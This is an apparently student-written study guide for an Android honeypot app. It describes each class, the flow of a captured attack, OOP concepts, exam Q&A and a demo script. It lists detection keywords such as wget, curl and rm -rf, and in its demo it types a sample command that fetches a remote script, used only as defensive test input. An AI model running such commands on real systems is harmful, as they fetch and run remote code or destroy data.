# 📖 PocketHoneypot — Study Guide

> **Module:** Mobile Development – Android  
> **Theme:** Cybersecurity  
> **Language:** Java · **Architecture:** Single-activity navigation · **minSdk:** 24

---

## (a) One Paragraph Per File

### Severity.java
An `enum` with four constants — `LOW`, `MEDIUM`, `HIGH`, `CRITICAL` — each carrying a human-readable label (e.g., "Critical"). It is used everywhere a threat level needs to be displayed or compared. The `ordinal()` values provide a natural ordering so the store can keep the **highest** severity when multiple rules match.

### AttackEvent.java
The **model** (data class) that represents one captured attack. It bundles the attacker's IP, the username and password they tried, the commands they typed, a millisecond timestamp, a source tag (`"REAL"` or `"SIMULATED"`), a severity level (defaults to `LOW`), and the name of the detection rule that matched. The constructor sets only the essentials; severity and rule name are written later by `AttackStore.addEvent()`.

### DetectionRule.java
An **abstract class** that defines the contract every detection rule must follow: `matches(event, history)`, `getSeverity()`, and `getDescription()`. It holds a protected `name` field set via a constructor that subclasses call with `super(name)`. This design lets `AttackStore` loop over an array of `DetectionRule` references and call methods polymorphically without knowing the concrete type.

### BruteForceRule.java
A concrete subclass of `DetectionRule`. It fires when the **same IP** has accumulated **5 or more events within the last 60 seconds** (including the current one). It counts matching events with a simple `for` loop over the history list. Its severity is `HIGH`.

### MaliciousCommandRule.java
A concrete subclass of `DetectionRule`. It fires when the username, password, or typed commands (lowercased) contain any keyword from a built-in array of suspicious strings (`wget`, `curl`, `/bin/sh`, `chmod`, `rm -rf`, etc.). Its severity is `CRITICAL`.

### AttackStore.java
The **singleton** that holds all application state: the `ArrayList<AttackEvent>` event log, a `HashMap<String,Integer>` counting attacks per IP, the array of `DetectionRule` objects, a single `OnNewAttackListener` reference, and a reference to the `HoneypotServer`. Its `addEvent()` method is `synchronized`, runs every rule via polymorphism, keeps the highest severity, trims events to 500, and notifies the listener. Other methods provide read-only snapshots for the UI.

### HoneypotServer.java
A fake Telnet/SSH server that opens a `ServerSocket` on port 2222. Each connecting client gets its own `Thread`. The server sends a fake Ubuntu banner, reads a username, a password, and up to 3 command lines (answering "command not found" to each), then builds one `AttackEvent` marked `"REAL"` and hands it to `AttackStore`. It **never executes, interprets, or forwards** anything. Lines are truncated to 200 characters. A `volatile boolean running` flag and `ServerSocket.close()` provide clean shutdown.

### AttackSimulator.java
A helper that creates fake attack events for demos. `simulateOne()` picks random values from arrays of safe RFC 5737 IPs, common usernames, common passwords, and a mix of harmless / malicious commands, then calls `addEvent()`. `simulateBurst()` spawns a background `Thread` that sends **6 events from the same random IP** with a 300 ms delay between each, which is enough to trigger the brute-force rule.

### AttackAdapter.java
A `RecyclerView.Adapter<ViewHolder>` that displays attack events in the Live Feed. Each item shows a colored severity badge, the IP in monospace, credentials, the time in `HH:mm:ss`, and the rule name. The inner `ViewHolder` class extends `RecyclerView.ViewHolder` and calls `super()`. A small `OnItemClickListener` interface lets the activity handle taps.

### DashboardActivity.java
The **launcher** activity — the first screen the user sees. It displays the honeypot status, three counter cards (Total / High / Critical), a proportional severity distribution bar, the top attacker IP, navigation cards to Live Feed and Detection Rules, and three action buttons (Simulate, Brute-force, Clear). The server auto-starts on launch. The activity registers an `OnNewAttackListener` in `onStart()` and removes it in `onStop()`, with every UI update wrapped in `runOnUiThread`. The server is stopped in `onDestroy()` only when `isFinishing()` is true.

### FeedActivity.java
Shows all attack events in a `RecyclerView`, newest first, with an empty-state message when no events exist. It registers a live listener in `onStart()` and refreshes in `onResume()`. Tapping an item calculates the correct store index (reversing the display order) and opens `DetailActivity` via an explicit `Intent`.

### DetailActivity.java
Displays full details for a single event: severity badge, IP, number of attacks from that IP, formatted date/time, source, username, password, commands typed, detection rule name, a plain-English "What does this mean?" explanation, and a "Recommended action" chosen by a `switch` on severity.

### RulesActivity.java
Lists every detection rule from `AttackStore.getRules()` in dynamically-built `MaterialCardView`s showing name, severity badge, and description. A final card explains the scoring logic: every event is checked by every rule, the highest severity wins, and the default is `LOW`. This screen demonstrates **polymorphism** — the code calls `getName()`, `getSeverity()`, and `getDescription()` on abstract `DetectionRule` references.

---

## (b) The Life of One Attack — 8 Steps

1. **Connection** — An attacker (or `nc localhost 2222`) connects to the `ServerSocket` in `HoneypotServer`. The server accepts the connection and spawns a new `Thread` for the client.

2. **Banner & Login** — The thread sends a fake Ubuntu banner (`"Ubuntu 22.04.3 LTS\r\nlogin: "`) and reads the username. It then sends `"Password: "` and reads the password.

3. **Shell Simulation** — The thread sends a fake shell prompt (`"root@server:~# "`) and reads up to 3 command lines. For each command, it replies `"bash: <cmd>: command not found"` followed by a new prompt.

4. **Event Creation** — The thread builds **one** `AttackEvent` with the client's IP, the username, the password, the commands joined by `" ; "`, and source `"REAL"`. The client socket is closed in a `finally` block.

5. **Rule Evaluation** — `AttackStore.addEvent()` loops over its `DetectionRule[]` array. Each rule's `matches()` method runs: `BruteForceRule` counts recent events from the same IP; `MaliciousCommandRule` scans for suspicious keywords. The highest matching severity and its rule name are set on the event.

6. **Storage** — The event is appended to the `ArrayList`. If the list exceeds 500 entries, the oldest event is removed. The per-IP counter `HashMap` is updated.

7. **Notification** — `addEvent()` calls `listener.onNewAttack(event)` if a listener is registered. This call happens on the **background thread** that handled the client.

8. **UI Update** — The listener in `DashboardActivity` (or `FeedActivity`) receives the callback and wraps every UI change in `runOnUiThread(() -> ...)`. The dashboard counters, severity bar, top attacker card, and feed list all refresh instantly.

---

## (c) OOP Concepts — Where They Appear

| OOP Concept | File(s) | Example |
|---|---|---|
| **Class** | All 13 files | Every `.java` file defines a class |
| **Constructor** | AttackEvent, DetectionRule, BruteForceRule, MaliciousCommandRule, HoneypotServer, AttackStore | `public AttackEvent(ip, user, pass, input, source)` |
| **Encapsulation** | AttackEvent, AttackStore, HoneypotServer | Private fields + public getters/setters |
| **Inheritance** | BruteForceRule, MaliciousCommandRule | `extends DetectionRule` |
| **`super()` call** | BruteForceRule, MaliciousCommandRule, AttackAdapter.ViewHolder | `super("Brute-force")`, `super(itemView)` |
| **Abstract class** | DetectionRule | `public abstract class DetectionRule` |
| **Abstract method** | DetectionRule | `abstract boolean matches(...)` |
| **Interface** | AttackStore, HoneypotServer, AttackAdapter | `OnNewAttackListener`, `StatusCallback`, `OnItemClickListener` |
| **`@Override`** | BruteForceRule, MaliciousCommandRule, AttackAdapter, all Activities | Overriding `matches()`, `onCreate()`, etc. |
| **Polymorphism** | AttackStore.addEvent(), RulesActivity | Calling `rules[i].matches()` on abstract references |
| **Enum** | Severity | `LOW`, `MEDIUM`, `HIGH`, `CRITICAL` with labels |
| **Singleton** | AttackStore | `private static AttackStore instance`, `getInstance()` |
| **Inner class** | AttackAdapter.ViewHolder | `static class ViewHolder extends RecyclerView.ViewHolder` |
| **Nested interface** | AttackStore, HoneypotServer, AttackAdapter | `interface OnNewAttackListener` |
| **ArrayList** | AttackStore, AttackAdapter | `ArrayList<AttackEvent> events` |
| **HashMap** | AttackStore | `HashMap<String,Integer> attacksPerIp` |
| **Array** | AttackSimulator, AttackStore, MaliciousCommandRule | `String[] FAKE_IPS`, `DetectionRule[] rules` |
| **Try/catch** | HoneypotServer, AttackSimulator | Socket I/O, `InterruptedException` |
| **Thread** | HoneypotServer, AttackSimulator | `new Thread(() -> ...).start()` |

---

## (d) 15 Likely Jury Questions with Answers

### 1. What is a honeypot and why is it useful?
A honeypot is a decoy system deliberately exposed to attract attackers. It has no legitimate users, so any connection is suspicious by definition. It lets defenders study attack techniques, collect credentials and payloads, and detect intruders early — all without risking real systems.

### 2. Why did you choose the Singleton pattern for AttackStore?
The entire app needs one shared list of events and one set of detection rules. A singleton guarantees there is exactly one `AttackStore` instance, accessible from any activity or background thread via `getInstance()`. This avoids passing data between activities through complex mechanisms.

### 3. How does polymorphism work in the rule evaluation loop?
`AttackStore` holds an array of `DetectionRule` references. At runtime, each element is actually a `BruteForceRule` or `MaliciousCommandRule`. When `rules[i].matches()` is called, Java dispatches to the correct overridden method based on the actual object type — this is runtime polymorphism (dynamic dispatch).

### 4. Why is `addEvent()` synchronized?
Events can arrive from multiple threads simultaneously (multiple client connections, the simulator's burst thread). Without `synchronized`, two threads could read and write the list at the same time, causing `ConcurrentModificationException` or data corruption.

### 5. Why use `volatile` for the `running` flag in HoneypotServer?
The `running` flag is written by the UI thread (when the user taps Stop) and read by the server's background thread. `volatile` ensures that the background thread sees the updated value immediately, rather than a stale cached copy.

### 6. Why do you call `runOnUiThread()`?
Android requires that all UI changes happen on the main (UI) thread. Our listeners are called from background threads (socket handler, simulator). `runOnUiThread()` posts the UI update to the main thread's message queue, preventing crashes.

### 7. What happens if you don't remove the listener in `onStop()`?
The listener holds a reference to the activity. If the activity is destroyed but the listener remains, the garbage collector cannot free the activity — this is a **memory leak**. Additionally, updating views of a destroyed activity would crash the app.

### 8. Why port 2222 instead of 22?
Android (and Linux in general) requires root privileges to bind to ports below 1024. Port 22 is the standard SSH port but is privileged. Port 2222 is a common unprivileged alternative that works without root.

### 9. How does the brute-force rule detect attacks?
It counts how many events from the **same IP** exist within the last 60 seconds (including the current event). If the count reaches 5 or more, it returns `true`. The 60-second window ensures that old, unrelated events don't trigger false positives.

### 10. Is this app safe? Could it be used for attacking?
Absolutely safe. The server **only reads** text from connections — it never executes, interprets, or forwards anything it receives. It makes no outgoing connections. The simulator uses RFC 5737 documentation IP addresses that are guaranteed never to route to real machines. It is a purely **defensive** educational tool.

### 11. What is the purpose of the abstract class DetectionRule?
It defines a **contract** that all rules must follow (methods `matches`, `getSeverity`, `getDescription`) while providing shared behavior (the `name` field and `getName()` getter). It enables the store to handle all rules uniformly through polymorphism, and it makes the system **extensible** — adding a new rule only requires creating a new subclass.

### 12. How do you handle the activity lifecycle properly?
We register the `OnNewAttackListener` in `onStart()` and remove it in `onStop()` so it exactly matches the visible lifecycle. We refresh data in `onResume()` to catch changes that happened while the activity was paused. We stop the server in `onDestroy()` only if `isFinishing()` is true, so rotation doesn't kill the server.

### 13. Why limit stored events to 500?
On a mobile device, memory is limited. Without a cap, a long-running honeypot could accumulate thousands of events and exhaust available RAM. The 500-event limit keeps memory usage bounded while retaining enough history for the brute-force rule's 60-second analysis window.

### 14. What is the difference between REAL and SIMULATED events?
`REAL` events come from actual network connections to the honeypot server — someone (or something) physically connected to port 2222. `SIMULATED` events are generated by `AttackSimulator` for testing and demos. The `source` field lets the user distinguish between genuine and synthetic data.

### 15. How would you extend this app with a new detection rule?
Create a new class that `extends DetectionRule`, call `super("Rule Name")` in its constructor, and implement `matches()`, `getSeverity()`, and `getDescription()`. Then add an instance to the `rules` array in `AttackStore`. No other code changes are needed — polymorphism handles the rest.

---

## (e) Demo Script — Exact Commands

### Prerequisites
- Android Studio installed with an emulator or a physical device connected via USB
- `adb` available in your PATH (from `C:\Android\sdk\platform-tools\`)

### Step 1: Build and Install
```bash
# Build the APK (already done)
.\gradlew.bat assembleDebug

# Install on the connected device/emulator
adb install -r app\build\outputs\apk\debug\app-debug.apk

# Launch the app
adb shell am start -n com.thunderlock.pockethoneypot/.DashboardActivity
```

### Step 2: Dashboard Overview
- The app opens showing the dark SOC-style dashboard
- The status card shows "● Listening on port 2222"
- All counters show 0

### Step 3: Simulate a Single Attack
- Tap **"⚡ Simulate Attack"**
- Watch the Total counter increment to 1
- The severity bar updates

### Step 4: Simulate a Brute-Force Burst
- Tap **"💥 Simulate Brute-Force"**
- Watch 6 events appear rapidly (one every 300ms)
- The 5th event from the same IP triggers the **BruteForceRule** → severity becomes **HIGH**
- The High counter shows ≥ 1
- Some events may also trigger **MaliciousCommandRule** → **CRITICAL**

### Step 5: View the Live Feed
- Tap the **"📡 Live Feed"** card
- See all events listed newest-first with colored badges
- Tap any event to see full details (IP, credentials, commands, explanation, recommended action)

### Step 6: View Detection Rules
- Go back and tap **"🔍 Detection Rules"**
- See both rules with their descriptions and the scoring explanation

### Step 7: Real Socket Test (Proves the Server Works)
```bash
# Forward port from your PC to the emulator
adb forward tcp:2222 tcp:2222

# Connect using telnet or netcat
# Windows (if telnet is enabled):
telnet localhost 2222

# Or use ncat/nc if available:
nc localhost 2222
```
Once connected:
1. Type a username (e.g., `root`) and press Enter
2. Type a password (e.g., `toor`) and press Enter  
3. Type a command: `wget http://203.0.113.9/x.sh` and press Enter
4. Go back to the app — a **CRITICAL** event should appear (MaliciousCommandRule matched on `wget`)

### Step 8: Clear Data
- Tap **"🗑 Clear Data"** to reset all counters and events

---

*Good luck with the exam! 🛡️*
